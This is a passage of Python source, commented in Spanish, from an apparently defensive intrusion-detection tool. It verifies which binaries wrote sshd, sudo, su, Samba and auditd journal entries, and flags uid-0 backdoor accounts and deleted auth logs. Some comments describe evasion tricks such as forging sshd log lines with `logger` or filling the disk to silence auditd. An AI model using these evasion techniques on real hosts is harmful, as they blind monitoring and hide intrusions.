    persona pueda aceptar ese origen como normal. `device`: el equipo de `arx remote` dado de alta con esa llave."""
    user, _, origin = item.partition("@")
    cert = (access or {}).get("cert")
    if device and not cert:
        detail = tr("{user} from {origin} with the key of the arx remote device {name} ({fp})", user=user, origin=origin,
                    name=device, fp=access["fingerprint"])
    elif cert:
        detail = tr("{user} from {origin} with a certificate from the CA {ca} (trusted since sealing)",
                    user=user, origin=origin, ca=cert["ca_fingerprint"])
    elif access and access.get("fingerprint"):
        detail = tr("{user} from {origin} with the key {fp} (known since sealing)",
                    user=user, origin=origin, fp=access["fingerprint"])
    else:
        detail = tr("{user} from {origin} with a key known since sealing", user=user, origin=origin)
    return {"sev": "low", "kind": "login_known", "detail": detail,
            "why": tr("the key belongs to a device enrolled with arx remote: only the origin is new") if device else
            tr("the key is one the sealed authorized_keys already trusts: only the origin is new"),
            "target": {"user": item, **({"access": note} if note else {})}, "set": "login_users", "item": item,
            "fp_key": f"login_known|{item}"}


LOGIND_DIR = "/run/systemd/sessions"
PROC_DIR = "/proc"
_NO_LOGINUID = ("4294967295", "-1")


def login_session(user: str, origin: str) -> dict | None:
    """`{"auid", "ses"}` de la sesión de login de `user` desde `origin`, o None si no se sabe con certeza.

    logind apunta cada sesión de sshd (cuenta, origen, proceso líder) y, con auditoría, su id ES el `ses` de los
    registros de auditd. No se fía de eso solo: el kernel, que es quien asigna el `ses`, tiene que dar el mismo id y
    el `loginuid` de esa cuenta para el líder. Si hay dos sesiones de la misma cuenta desde el mismo origen no se
    sabe de cuál es el acceso, y no se adivina."""
    try:
        names = [n for n in os.listdir(LOGIND_DIR) if n.isdigit()]
    except OSError:
        return None
    found = []
    for name in names:
        try:
            with open(os.path.join(LOGIND_DIR, name), encoding="utf-8", errors="replace", newline="\n") as f:
                data = dict(line.rstrip("\n").partition("=")[::2] for line in f if "=" in line)
        except OSError:
            continue
        if data.get("SERVICE") == "sshd" and data.get("USER") == user and data.get("REMOTE_HOST") == origin:
            found.append((name, data))
    if len(found) != 1:
        return None
    sid, data = found[0]
    leader = data.get("LEADER", "")
    if not leader.isdigit():
        return None
    try:
        with open(os.path.join(PROC_DIR, leader, "sessionid"), newline="\n") as f:
            ses = f.read().strip()
        with open(os.path.join(PROC_DIR, leader, "loginuid"), newline="\n") as f:
            auid = f.read().strip()
    except OSError:
        return None
    if ses != sid or auid != data.get("UID") or auid in _NO_LOGINUID or not auid.isdigit():
        return None
    return {"auid": auid, "ses": ses}


def journald() -> bool:
    """¿Hay journal al que preguntar en este servidor?"""
    return bool(runcmd.tool("journalctl") and os.path.exists(JOURNAL_SOCKET))


def accepted_logins(since: str = "-30d", strict: bool = False) -> set[str]:
    """`cuenta@origen` de los accesos aceptados. Lo usa el aprendizaje: si solo aprendiera de `who`, cada `ssh -T`,
    `scp` o Ansible legítimo saldría como acceso nuevo.

    Solo del journal, y solo de lo que escribió un binario de sshd (`_EXE`): rsyslog escribe en auth.log lo que le
    llegue, y un `logger -t sshd` de cualquier usuario metería un «Accepted … for root from <su IP>» que la base
    sellaría como conocido, y los accesos reales desde ahí no avisarían (HZ#M4-1 de Q). Sin journald, o si no
    contesta, no se aprende de ningún fichero: un `ssh -T` o un `scp` saldrá una vez como
    acceso nuevo y se acepta con `arx accept`. Avisar de un acceso falso es ruido; sellarlo, un punto ciego.
    Con `strict`, un journal que no contesta lanza OSError: no es lo mismo que no haber entrado nadie."""
    if not journald():
        return set()
    text = recon._run(["journalctl", "--no-pager", "-q", "-o", "json", "--since", since, *_SSHD_COMM], timeout=30)
    if text is None:
        if strict:
            raise OSError("journalctl did not answer")
        return set()
    return {f"{m.group(1)}@{m.group(2)}" for line in _sshd_entries(text) if (m := AUTH_OK_RE.match(line))}


_just: dict = {"at": None, "got": []}


def accesses_now(item: str) -> list[dict]:
    """Los accesos de `cuenta@origen` que sshd acaba de apuntar, para una sesión que `who` ya ve y cuyo registro este
    barrido leyó justo antes de que entrara. Solo lo que avala el journal (vouched): esto puede rebajar un aviso. Las
    sesiones de un barrido se miran una detrás de otra: se pregunta una vez por todas."""
    if not (runcmd.tool("journalctl") and os.path.exists(JOURNAL_SOCKET)):
        return []
    if _just["at"] is None or not 0 <= time.monotonic() - _just["at"] < 1.0:
        text = recon._run(["journalctl", "--no-pager", "-q", "-o", "json", "--since", "-10min", *_SSHD_COMM], timeout=10)
        _just.update(got=[{**access, "vouched": True} for line in _sshd_entries(text or "")
                          if vouched(line) and (access := parse_accepted(line))], at=time.monotonic())
    return [dict(a) for a in _just["got"] if f"{a['user']}@{a['origin']}" == item]


def detect_uid0_accounts(known=(), accounts: list | None = None) -> list[dict]:
    """Toda cuenta con uid 0 distinta de root es root con otro nombre: una puerta trasera
    clásica. No se aprende nunca sola: si ya estaba al instalar, también se avisa."""
    if accounts is None:
        import pwd

        accounts = [(p.pw_name, p.pw_uid) for p in pwd.getpwall()]
    return [{"sev": "crit", "kind": "uid0_account",
             "detail": tr("account with uid 0 other than root: {name}", name=name),
             "why": tr("it has all of root's powers under another name; installed by someone who "
                       "wants to come back unnoticed. If legitimate, accept it"),
             "target": {"user": name}, "set": "uid0_accounts", "item": name,
             "fp_key": f"uid0_account|cuenta con uid 0 distinta de root: {name}"}
            for name, uid in accounts if uid == 0 and name != "root" and name not in known]


@serialized("sensors_cursor", soft=True)
def _log_vanished(path: str | None) -> dict | None:
    """El log que se venía leyendo ya no está. Un rotado crea otro al instante; que no haya
    ninguno es que lo borraron. Se avisa una vez: el cursor se olvida para no repetirlo."""
    if path is not None:
        return None
    cursors = config.read_json(_cursor_path())
    if "authlog" not in cursors:
        return None
    del cursors["authlog"]
    config.write_json(_cursor_path(), cursors, soft=True)
    return {"sev": "high", "kind": "log_tamper", "detail": tr("the authentication log disappeared"),
            "fp_key": "log_tamper|el log de autenticación desapareció",
            "why": tr("deleting the authentication log is anti-forensic: someone is wiping traces")}


# ── quién escribe de verdad las líneas de sshd (M4) ──────────────────────────
# `_COMM` lo puede imitar cualquier usuario con un binario llamado `sshd`. `_EXE` (el /proc/<pid>/exe que anota
# journald) no: solo vale lo que escribió un binario de sshd de verdad. Cuáles son depende de la distribución y de la
# versión (OpenSSH 10 separa `sshd-session` y `sshd-auth`), así que no se adivinan: salen de la lista de ficheros del
# paquete, de las rutas que el propio sshd lleva compiladas y, solo si existen, de las conocidas.
JOURNAL_SOCKET = "/run/systemd/journal/socket"
DPKG_SSHD_LIST = "/var/lib/dpkg/info/openssh-server.list"
SSHD_BINARY: str | None = None  # None: el de `PATH` (o /usr/sbin/sshd)
SSHD_EXE_CANDIDATES = ("/usr/sbin/sshd", "/usr/lib/openssh/sshd-session", "/usr/lib/openssh/sshd-auth",
                       "/usr/libexec/openssh/sshd-session", "/usr/libexec/openssh/sshd-auth",
                       "/usr/lib/ssh/sshd-session", "/usr/lib/ssh/sshd-auth",
                       "/usr/sbin/sshd-session", "/usr/sbin/sshd-auth")
_SSHD_NAMES = ("sshd", "sshd-session", "sshd-auth")
_COMPILED_EXE = re.compile(rb"/[\w./+-]+/sshd(?:-session|-auth)?(?=\x00)")
_sshd_exes_cache: list = [None]  # [(clave de ficheros, (rutas, helpers que sshd menciona))]


def clear_sshd_exes_cache() -> None:
    _sshd_exes_cache[0] = None


def _sshd_binary() -> str | None:
    if SSHD_BINARY is not None:
        return SSHD_BINARY if os.path.isfile(SSHD_BINARY) else None
    return runcmd.tool("sshd") or ("/usr/sbin/sshd" if os.path.isfile("/usr/sbin/sshd") else None)


def _file_key(path: str | None) -> tuple | None:
    try:
        st = os.stat(path) if path else None
    except OSError:
        return None
    return statsig.sig(st) if st else None


def _discover_sshd_exes() -> tuple[list[str], list[str]]:
    """(binarios de sshd que existen, helpers que el binario de sshd menciona: `sshd-session`, `sshd-auth`)."""
    found: list[str] = []

    def add(path: str) -> None:  # ejecutable: la lista del paquete también trae /etc/pam.d/sshd
        if os.path.basename(path) in _SSHD_NAMES and os.path.isfile(path) and os.access(path, os.X_OK):
            for p in (path, os.path.realpath(path)):
                if p not in found:
                    found.append(p)

    try:
        with open(DPKG_SSHD_LIST, encoding="utf-8", errors="replace", newline="\n") as f:
            for line in f:
                add(line.strip())
    except OSError:
        pass
    binary, mentions = _sshd_binary(), []
    if binary:
        add(binary)
        try:
            with open(binary, "rb") as f:
                data = f.read(16 << 20)
        except OSError:
            data = b""
        for m in _COMPILED_EXE.finditer(data):
            add(m.group(0).decode("ascii", "replace"))
        mentions = [n for n in ("sshd-session", "sshd-auth") if n.encode() in data]
    for path in SSHD_EXE_CANDIDATES:
        add(path)
    return found, mentions


def _sshd_discovery() -> tuple[list[str], list[str]]:
    key = (_file_key(_sshd_binary()), _file_key(DPKG_SSHD_LIST))
    hit = _sshd_exes_cache[0]
    if hit and hit[0] == key:
        return hit[1]
    found = _discover_sshd_exes()
    _sshd_exes_cache[0] = (key, found)
    return found


def sshd_exes() -> list[str]:
    """Los binarios de sshd de este host, con la variante «(deleted)» de lo que un paquete actualizó sin que sshd se
    reiniciara (`/proc/<pid>/exe` lo dice así)."""
    found, _ = _sshd_discovery()
    return found + [p + " (deleted)" for p in found]


def sshd_exes_filter() -> list[str] | None:
    """Los `_EXE` con los que filtrar el journal, o None si no se puede fijar el emisor sin arriesgarse a quedar
    ciego: sin ningún binario de sshd, o con un sshd que menciona `sshd-session`/`sshd-auth` cuyo binario no aparece
    en ningún sitio conocido (sus líneas llevarían otro `_EXE` y no se verían ni los accesos ni los fallos)."""
    found, mentions = _sshd_discovery()
    if not found:
        return None
    names = {os.path.basename(p) for p in found}
    if any(m not in names for m in mentions):
        return None
    return sshd_exes()


_SSHD_COMM = ["_COMM=sshd", "_COMM=sshd-session", "_COMM=sshd-auth"]  # OpenSSH 10 separa la parte de antes de autenticar
_SSHD_COMM_ALL = ["_COMM=sshd", "+", "_COMM=sshd-session", "+", "_COMM=sshd-auth"]   # en OR para journalctl
# W7 (0.1.0): sudo y su van por el mismo seguidor (un solo journalctl). `_COMM` se imita: solo cuenta lo que lleva el
# `_EXE` del binario de verdad; sin journald (auth.log, que escribe cualquiera con `logger`) no se leen.
# los programas de sudo y su, por su nombre: también sudo-rs (en Ubuntu es el sudo de serie, y el de siempre, sudo.ws)
_LOCAL_AUTH_KIND = {"sudo": "sudo", "sudo-rs": "sudo", "sudo.ws": "sudo", "su": "su", "su-rs": "su"}
_LOCAL_AUTH_COMM = [f"_COMM={n}" for n in _LOCAL_AUTH_KIND]
# B100 (ATT&CK): con el disco lleno, auditd deja de escribir y lo dice una vez («suspending logging»); Arx
# seguía viendo el proceso y sus reglas, y la autoría quedaba ciega 45 min.
_AUDITD_COMM = ["_COMM=auditd"]
_AUDITD_EXES = {"/usr/sbin/auditd", "/sbin/auditd"}
_AUDITD_SUSPEND_RE = re.compile(r"suspending logging|no space left on logging partition|disk (?:is )?full|"
                                r"is low on disk space", re.I)
_auditd_alarm: list[str] = []
AUDIT_LOG_DIR = "/var/log/audit"
AUDIT_SPACE_MIN_BYTES = 100 << 20   # por debajo de esto auditd (admin_space_left de serie: 50 MB) está a punto de parar
# dónde está cada uno → cuál es. En /usr/lib/cargo/bin pone Ubuntu los de sudo-rs, con el nombre de los de siempre
_LOCAL_AUTH_EXES = {**{f"{d}/{n}": kind for d in ("/usr/bin", "/bin") for n, kind in _LOCAL_AUTH_KIND.items()},
                    "/usr/sbin/su": "su", "/usr/lib/cargo/bin/sudo": "sudo", "/usr/lib/cargo/bin/su": "su"}
# Un sudo o un su que termina antes de que journald mire su /proc llega sin `_EXE`, y a menudo sin `_COMM` (4 de 20
# medidos en Debian 13): se pide también por el nombre que lleva el mensaje, y el programa lo dice `_name_local_auth`.
_LOCAL_AUTH_NAMES = tuple(_LOCAL_AUTH_KIND)
_LOCAL_AUTH_MATCH = [*(f"SYSLOG_IDENTIFIER={n}" for n in _LOCAL_AUTH_NAMES), "+"]
_LOCAL_AUTH_MAX = 2000
_local_auth: list[tuple[str, str]] = []   # (comm, mensaje) pendientes para el barrido
# H4 (campo 0.1.2rc3): con `logging = systemd`, Samba escribe sus «Auth:» en el journal y no en /var/log/samba. Van por
# el mismo seguidor, por su `_EXE` (sus procesos hijos se llaman «smbd[<ip>]»: `_COMM` no sirve), y solo si el binario
# existe (sin Samba, el filtro del journal queda como siempre). Solo la línea de autenticación: authsvc la juzga.
SMBD_EXES = ("/usr/sbin/smbd", "/usr/sbin/samba", "/usr/local/samba/sbin/smbd", "/usr/local/samba/sbin/samba")
_SMB_MAX = 5000
_smb_lines: list[str] = []


def _smbd_match() -> list[str]:
    """La parte del filtro de journalctl para Samba: «_EXE=… +» delante del resto (en OR con él), o nada sin Samba (ni
    fuera de Linux: macOS trae su propio /usr/sbin/smbd)."""
    exes = [p for p in SMBD_EXES if os.path.exists(p)] if sys.platform.startswith("linux") else []
    return [*(f"_EXE={p}" for p in exes), "+"] if exes else []


def _svc_match() -> list[str]:
    """0.1.3 · B51: y la de los demás servicios con contraseña (correo, bases de datos, VPN), con la misma forma."""
    exes = authlogs.writers() if sys.platform.startswith("linux") else []
    return [*(f"_EXE={p}" for p in exes), "+"] if exes else []


def journal_on() -> bool:
    """¿Hay un journal del que leer? (si lo hay, los ficheros que rellena rsyslog dirían lo mismo dos veces)"""
    return bool(runcmd.tool("journalctl") and os.path.exists(JOURNAL_SOCKET))


_smb_partial: dict[str, tuple] = {}   # _PID → ("head", "", t) | ("cont", trozos, t) | ("maybe", mensaje, t)
_SMB_PARTIAL_MAX = 64 * 1024
_SMB_CHUNK = 4090   # Samba corta cada trozo a los 4095 bytes: uno así de largo puede seguir
SMB_MAYBE_S = 2.0   # N6: un trozo lleno que en este tiempo no siguió (o cuyo proceso ya no existe) se juzga entero


def _smb_put(pid: str, kind: str, text: str) -> None:
    while len(_smb_partial) >= 256:
        _smb_partial.pop(next(iter(_smb_partial)))
    _smb_partial[pid] = (kind, text, time.monotonic())


def _smb_settle(now: float | None = None) -> None:
    """N6: lo que espera a saber si sigue y ya no va a seguir (su proceso, uno por conexión, salió tras el intento, o
    pasó SMB_MAYBE_S): un trozo lleno se juzga como el mensaje entero que es; lo demás pendiente se descarta."""
    now = time.monotonic() if now is None else now
    for pid, (kind, text, t) in list(_smb_partial.items()):
        gone = sys.platform.startswith("linux") and pid.isdigit() and not os.path.exists(f"/proc/{pid}")
        if now - t < SMB_MAYBE_S and not gone:
            continue
        _smb_partial.pop(pid, None)
        if kind == "maybe":
            _smb_judge(text)


def _smb_judge(msg: str) -> None:
    from arx.modules import authsvc
    if ("Auth: [" in msg or '"Authentication"' in msg) and len(_smb_lines) < _SMB_MAX and authsvc.smb_event(msg):
        _smb_lines.append(msg)


def _smb_journal(pid: str, msg: str) -> None:
    """A1 y B1 (revisión), lo mismo que con el fichero de texto. En el journal, cada línea de Samba es una entrada: la
    cabecera («[fecha, nivel] auth/auth_log.c:N(log_authentication_event_human_readable)», en la columna 0) y luego el
    mensaje (dos espacios delante). Solo cuenta la entrada que sigue, en el mismo proceso, a esa cabecera: lo que otra
    parte de Samba escribe con la cuenta del cliente sin escapar (los DEBUG de auth.c y ntlmssp con un salto de línea en
    la cuenta) llega sangrado y detrás de otra cabecera, y la línea JSON que sigue a la «Auth:» ya no cuenta dos veces.
    Un mensaje de más de 4095 bytes sigue en la entrada siguiente (« +>» al final del trozo, o como entrada propia): se
    une antes de juzgar, y un trozo que puede seguir no se juzga hasta saber que no sigue (el primer trozo de una cuenta
    de 4 KB ya no pasa por una línea entera). Solo se guardan los fallos y los accesos con cuenta: miles de sesiones
    anónimas no llenan el cupo antes que las contraseñas probadas. Lo que diga se confirma con el núcleo antes de
    bloquear a nadie (authsvc)."""
    from arx.modules import authsvc
    msg = msg.rstrip("\n")
    kind, text, _t = _smb_partial.pop(pid, ("", "", 0.0))
    if kind == "maybe":
        if msg.strip() == "+>":
            _smb_put(pid, "cont", text)
            return
        _smb_judge(text)   # acabó justo ahí
        kind = ""
    if kind == "cont" and msg.startswith("  "):
        text = text + msg[2:]
    elif authsvc.smb_head(msg):
        _smb_put(pid, "head", "")
        return
    elif kind == "head" and msg.startswith("  "):
        text = msg
    else:
        return   # sin su cabecera delante, o lo pendiente no siguió (no se juzga a medias)
    if len(text) > _SMB_PARTIAL_MAX:
        return
    if text.endswith(" +>"):
        _smb_put(pid, "cont", text[:-3])
    elif len(msg.encode("utf-8", "replace")) >= _SMB_CHUNK:
        _smb_put(pid, "maybe", text)
    else:
        _smb_judge(text)


def take_smb_lines() -> list[str]:
    """Las líneas de autenticación de Samba que llegaron por el journal desde la última vez (authsvc)."""
    _smb_settle()
    got, _smb_lines[:] = list(_smb_lines), []
    return got


# 0.1.2 (contención-identidad, revisión S3): los «Accepted …» que escribió el sshd de ROOT desde su propia unidad
# (`_UID=0` y `_SYSTEMD_UNIT` de ssh): solo esos valen como origen verificado de un acceso (la IP que se bloquea al
# confirmarse una intrusión). Un `_EXE` de sshd lo tiene también un sshd lanzado por un usuario.
_VOUCHED: dict[str, None] = {}
_SSH_UNIT_RE = re.compile(r"^(?:ssh|sshd)(?:@[^/]*)?\.service$")


def vouched(line: str) -> bool:
    return line in _VOUCHED


def _sshd_entries(out: str, stamped: bool = False) -> list:
    """Los mensajes de sshd de una salida `journalctl -o json`, decidiendo por entrada con su `_EXE`.

    Con los binarios de sshd fijados, solo lo que lleva el `_EXE` de uno de ellos. Sin `_EXE` (el proceso murió antes de
    que journald mirara su /proc) podría ser cualquiera que escribió con el nombre «sshd» y salió a tiempo: con fallos
    así elegía a qué IP bloqueaba Tier 1 (HZ#1 de Q). Lo que de verdad llega sin `_EXE` son los cierres de los
    escáneres (piloto A: ~8 de cada 100 líneas, ningún acceso ni fallo de contraseña), que no se usan. Sin binarios
    fijados, todo (como antes)."""
    entries = []
    for raw in textlines(out):
        try:
            e = json.loads(raw)
        except ValueError:
            continue
        if isinstance(e, dict) and _name_local_auth(e):
            entries.append(e)
    return _sshd_entries_from(entries, stamped)


def _name_local_auth(e: dict) -> bool:
    """¿Sigue adelante esta entrada del journal? Las que se llaman sudo o su, solo si las escribió ese programa: lo dice
    `_EXE` y, si no lo trae, lo que vio el núcleo (qué corría ese número de proceso a la hora del mensaje), que se
    apunta en ella. Si no consta, no."""
    tag = e.get("SYSLOG_IDENTIFIER")   # si quien escribe lo repite, journald da una lista
    if not any(n in _LOCAL_AUTH_NAMES for n in (e.get("_COMM"), *(tag if isinstance(tag, list) else (tag,)))):
        return True
    exe = _exe(e) or _exe_when_sent(e)
    if exe not in _LOCAL_AUTH_EXES:
        return False
    e["_EXE"], e["_COMM"] = exe, _LOCAL_AUTH_EXES[exe]
    return True


def _exe(e: dict) -> str | None:
    """El programa que dice esa entrada del journal, si es una ruta: con octetos que no son UTF-8, journald da una lista."""
    exe = e.get("_EXE")
    return exe if isinstance(exe, str) else None


def _exe_when_sent(e: dict) -> str | None:
    """El programa que escribió esa entrada, por su `_PID` y su hora. La hora es la que puso el núcleo al enviarla
    (`_SOURCE_REALTIME_TIMESTAMP`), pasada al reloj monotónico con las dos de cuando journald la recibió."""
    from arx.modules import origin
    try:
        if e.get("_BOOT_ID") != _boot_id().replace("-", ""):     # journald lo escribe sin guiones
            return None
        sent = int(e["_SOURCE_REALTIME_TIMESTAMP"]) - int(e["__REALTIME_TIMESTAMP"]) + int(e["__MONOTONIC_TIMESTAMP"])
        return origin.ran_by(int(e["_PID"]), sent * 1000)
    except (KeyError, TypeError, ValueError, OSError):
        return None
    except Exception as _err:  # noqa: BLE001  quien lee el journal sigue con la entrada siguiente
        vitals.swallowed("sensors._exe_when_sent", _err)
        return None


# Revisión 0.1.2, 04-B7: el seguidor guardaba cada línea JSON entera del journal (~1 KB con todos sus campos): 20.000
# en cola eran ~20 MB. Solo hacen falta estos campos; el cursor se guarda aparte (el de la última línea en cola).
# `_UID` y `_SYSTEMD_UNIT` también: sin ellos, lo que llegaba por el seguidor nunca valía como acceso del sshd de root
# en su unidad (vouched, S3), solo lo leído por barrido
_ENTRY_FIELDS = ("MESSAGE", "_EXE", "_COMM", "_UID", "_SYSTEMD_UNIT", "_PID", "__REALTIME_TIMESTAMP")


def _compact(e: dict) -> dict:
    out = {k: e[k] for k in _ENTRY_FIELDS if k in e}
    if str(e.get("MESSAGE") or "").startswith("Accepted "):   # el libro de accesos lo sitúa sin el reloj de pared
        out.update({k: e[k] for k in ("__MONOTONIC_TIMESTAMP", "_BOOT_ID") if k in e})
    return out


_journal_verified = [True]   # ¿lo último que se leyó del journal venía filtrado por el _EXE de sshd?


def _sshd_entries_from(entries: list[dict], stamped: bool = False) -> list:
    """Lo de `_sshd_entries` con las entradas ya leídas (las del seguidor llegan así)."""
    exes = sshd_exes_filter()
    lines = []
    for e in entries:
        msg = e.get("MESSAGE")
        if isinstance(msg, list):  # journald da bytes sueltos si el mensaje no es UTF-8
            msg = bytes(b & 0xFF for b in msg if isinstance(b, int)).decode("utf-8", "replace")
        if not isinstance(msg, str):
            continue
        exe = _exe(e)
        if exe in SMBD_EXES:   # H4: Samba en el journal, nunca como línea de sshd
            if str(e.get("_UID")) == "0":
                _smb_journal(str(e.get("_PID") or ""), msg)
            continue
        if exe in authlogs.WRITER:   # B51: correo, bases de datos y VPN; nunca como línea de sshd
            authlogs.put(exe, msg)
            continue
        if e.get("_COMM") == "auditd":
            if exe in _AUDITD_EXES and _AUDITD_SUSPEND_RE.search(msg) and len(_auditd_alarm) < 10:
                _auditd_alarm.append(msg[:200])
            continue   # nunca como línea de sshd
        if e.get("_COMM") in ("sudo", "su"):
            if exe in _LOCAL_AUTH_EXES and len(_local_auth) < _LOCAL_AUTH_MAX:
                _local_auth.append((e["_COMM"], msg))
            continue  # nunca como línea de sshd
        if exes is not None and exe not in exes:
            continue
        _journal_verified[0] = exes is not None   # M3: solo con el emisor fijado por su _EXE es sshd de verdad
        if msg.startswith("Accepted ") and str(e.get("_UID")) == "0" \
                and _SSH_UNIT_RE.match(str(e.get("_SYSTEMD_UNIT") or "")):
            _VOUCHED[msg] = None
            while len(_VOUCHED) > 256:
                _VOUCHED.pop(next(iter(_VOUCHED)))
        if not stamped and exes is not None and msg.startswith("Accepted ") and str(e.get("_UID")) == "0":
            _to_access_book(e, msg)
        lines.append((_journal_time(e), msg) if stamped else msg)
    return lines


def _to_access_book(e: dict, msg: str) -> None:
    """Un acceso que escribió el sshd de root, con su proceso y su momento, al libro de accesos."""
    from arx.modules import accessbook
    try:
        boot = e.get("_BOOT_ID")
        earlier = boot is not None and boot != _boot_id().replace("-", "")
        mono = int(e["__MONOTONIC_TIMESTAMP"]) / 1e6 if "__MONOTONIC_TIMESTAMP" in e else None
        accessbook.note_access(parse_accepted(msg), "journal", pid=int(e.get("_PID") or 0) or None,
                               mono=mono, wall=_journal_time(e), earlier=earlier)
    except Exception as _err:  # noqa: BLE001 - quien lee el journal sigue con la entrada siguiente
        vitals.swallowed("sensors._to_access_book", _err)


def _journal_time(e: dict) -> float | None:
    try:
        return int(e["__REALTIME_TIMESTAMP"]) / 1_000_000
    except (KeyError, TypeError, ValueError):
        return None


def first_accepted_login(ip: str, since: str = "-90d") -> float | None:
    """Cuándo entró por primera vez alguien desde esa IP exacta (dentro de lo que guarda el journal), con un acceso
    aceptado que escribió un binario de sshd: el mismo filtro `_EXE` que el resto. None sin journald, si no contesta o
    si no hay ninguno. Lo usa la red de Arx para saber desde cuándo es de verdad un origen legítimo; con el journal
    rotado sale una fecha más reciente que la real, nunca una más vieja."""
    try:
        want = ipaddress.ip_address(ip)
    except ValueError:
        return None
    if not (runcmd.tool("journalctl") and os.path.exists(JOURNAL_SOCKET)):
        return None
    # solo los accesos aceptados (pocos), no los miles de fallos de una fuerza bruta
    text = recon._run(["journalctl", "--no-pager", "-q", "-o", "json", "--since", since, "--grep", "^Accepted ",
                       *_SSHD_COMM], timeout=30)
    if not text:
        return None
    first = None
    for ts, line in _sshd_entries(text, stamped=True):
        m = AUTH_OK_RE.match(line)
        if not m or ts is None:
            continue
        try:
            if ipaddress.ip_address(m.group(2)) != want:
                continue
        except ValueError:
            continue
        first = ts if first is None else min(first, ts)
    return first


# ── M5.4b: un solo `journalctl -f` en vez de uno por barrido ──────────────────
# Cada barrido lanzaba un `journalctl` (u24 0,023 %, d13 0,038 % de un núcleo). En el daemon, un seguidor
# persistente deja lo nuevo en una cola; el barrido la vacía y solo entonces avanza el cursor, así que una caída no pierde
# nada (como mucho relee lo que no se llegó a consumir). Si el seguidor falta o muere, se vuelve a la lectura por barrido.
# Revisión 0.1.2, 04-A2: si moría el HILO lector con `journalctl -f` vivo (o se atascaba), `_follow_drain` devolvía []
# para siempre: ciego a los accesos SSH y a la fuerza bruta sin que nada lo dijera. Ahora `follow_health` (lo mira el
# guardián en cada barrido, vitals) da por caído un seguidor con el lector muerto, y si lleva FOLLOW_PROBE_S sin
# entregar nada, pregunta una vez al journal por su última línea de los mismos programas: si el journal tiene algo más
# nuevo que lo entregado (y no de hace un instante), el seguidor está atascado y se relanza.
FOLLOW_MAX_LINES = 20000  # tope de la cola; lo que no cabe se cuenta y el barrido sigue por el cursor
FOLLOW_RESTART_S = 30.0
FOLLOW_PROBE_S = 900.0    # en silencio tanto tiempo: una consulta al journal para saber si es silencio o atasco
FOLLOW_PROBE_GRACE_S = 60.0
FOLLOW_MATCH_S = 60.0     # cada cuánto se mira si hay programas nuevos que seguir (unos `stat`)
_follow: dict = {"proc": None, "lines": [], "lost": 0, "cursor": None, "started": 0.0, "lock": None, "on": False,
                 "thread": None, "last_at": None, "last_ts": None, "started_wall": None, "probed": 0.0,
                 "paused_at": None, "error": None, "match": None, "match_at": 0.0}


def _follow_cmd(cursor_text: str | None) -> list[str]:
    start = [f"--after-cursor={cursor_text}"] if cursor_text else ["-n", "0"]
    return ["journalctl", "--no-pager", "-q", "-f", "-o", "json", *_LOCAL_AUTH_MATCH, *_svc_match(), *_smbd_match(),
            *_LOCAL_AUTH_COMM, *_AUDITD_COMM, *start, *_SSHD_COMM]


# P0-2 (plan definitivo de 0.1.0): un acceso aceptado o un sudo/su fallido despiertan al guardián en el acto. Antes,
# el acceso del bot del señuelo esperaba al barrido siguiente (hasta 30 s) para empezar su historia. Solo adelanta el
# barrido: lo que vale como prueba lo sigue decidiendo `read_auth_log` con el `_EXE` de cada línea.
# Un fallo de contraseña de sshd NO despierta: en un servidor expuesto la fuerza bruta no para y cada intento sería un
# barrido completo (eso lo frena el bloqueo de IP del barrido de siempre). Solo los fallos de sudo y su.
_LOGIN_WAKE = '"Accepted '
_SUDO_WAKE = ("NOT in sudoers", "authentication failure", "incorrect password attempt")
_follow_wake: list = [None]


def _wakes(line: str) -> bool:
    if _LOGIN_WAKE in line:
        return True
    return bool(_SUDO_COMM_RE.search(line)) and any(k in line for k in _SUDO_WAKE)


def _wakes_entry(e: dict) -> bool:
    """`_wakes` sobre la entrada ya leída."""
    msg = e.get("MESSAGE")
    if not isinstance(msg, str):
        return False
    if msg.startswith("Accepted "):
        return True
    return e.get("_COMM") in ("sudo", "su") and any(k in msg for k in _SUDO_WAKE)


_SUDO_COMM_RE = re.compile(r'"_COMM"\s*:\s*"(?:sudo|su)"')   # con o sin espacios: el formato varía con systemd


def set_follow_wake(fn) -> None:
    _follow_wake[0] = fn


def _follow_reader(proc) -> None:
    try:
        for line in proc.stdout:
            if not line.strip():
                continue
            try:
                e = json.loads(line)
            except ValueError:
                continue
            if not isinstance(e, dict):
                continue
            ours = _name_local_auth(e)
            with _follow["lock"]:
                cur = _follow.get("proc")
                if cur is not None and cur is not proc:
                    return   # G-N5: un lector de un journalctl ya sustituido no añade nada a la cola del nuevo (lo
                    # que añada entre follow_stop y el arranque siguiente lo vacía follow_start)
                if len(_follow["lines"]) < FOLLOW_MAX_LINES:
                    # B51: de los demás servicios, solo las líneas de acceso y sin pasar de media cola: un correo con
                    # mucho tráfico no le quita el sitio a sshd
                    if ours and (_exe(e) not in authlogs.WRITER or (
                            len(_follow["lines"]) < FOLLOW_MAX_LINES // 2
                            and authlogs.wanted(e["_EXE"], e.get("MESSAGE")))):
                        _follow["lines"].append(_compact(e))
                    if isinstance(e.get("__CURSOR"), str):
                        _follow["cursor"] = e["__CURSOR"]
                else:
                    _follow["lost"] += 1
                _follow["last_at"] = time.monotonic()
                _follow["last_ts"] = _journal_time(e) or _follow["last_ts"]
            wake = _follow_wake[0]
            if wake is not None and ours and _wakes_entry(e):
                try:
                    wake("login")
                except Exception as _err:  # noqa: BLE001 - despertar es un adelanto; el barrido llega igual
                    vitals.swallowed("sensors._follow_reader", _err)
                    pass
    except Exception as e:  # noqa: BLE001 - el guardián lo ve (follow_health) y lo relanza
        _follow["error"] = f"{type(e).__name__}: {e}"[:200]


def follow_start() -> bool:
    """Arranca (o rearranca) el seguidor. Solo el daemon lo llama; `--once` y la CLI siguen leyendo por barrido."""
    import threading
    if not (runcmd.tool("journalctl") and os.path.exists(JOURNAL_SOCKET)):
        return False
    if _follow["lock"] is None:
        _follow["lock"] = threading.Lock()
    cursor = config.state_dir() / "journal-sshd.cursor"
    fresh = config.state_dir() / "journal-sshd.fresh"
    if not cursor.exists() and not fresh.exists():
        if _journal_sshd_lines(follow=False) is None:  # el primer arranque fija el cursor al final, como siempre
            return False
    try:
        text = textread(cursor, encoding="utf-8").strip() if cursor.exists() else None
    except OSError:
        text = None
    try:
        _follow.update(match=[*_svc_match(), *_smbd_match()], match_at=time.monotonic())
        argv = _follow_cmd(text or None)
        exe, env = runcmd.prepare(argv)   # journalctl del sistema, con el entorno mínimo (como runcmd.run)
        proc = subprocess.Popen(argv, executable=exe, env=env, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                                text=True, errors="replace", bufsize=1)
    except OSError:
        return False
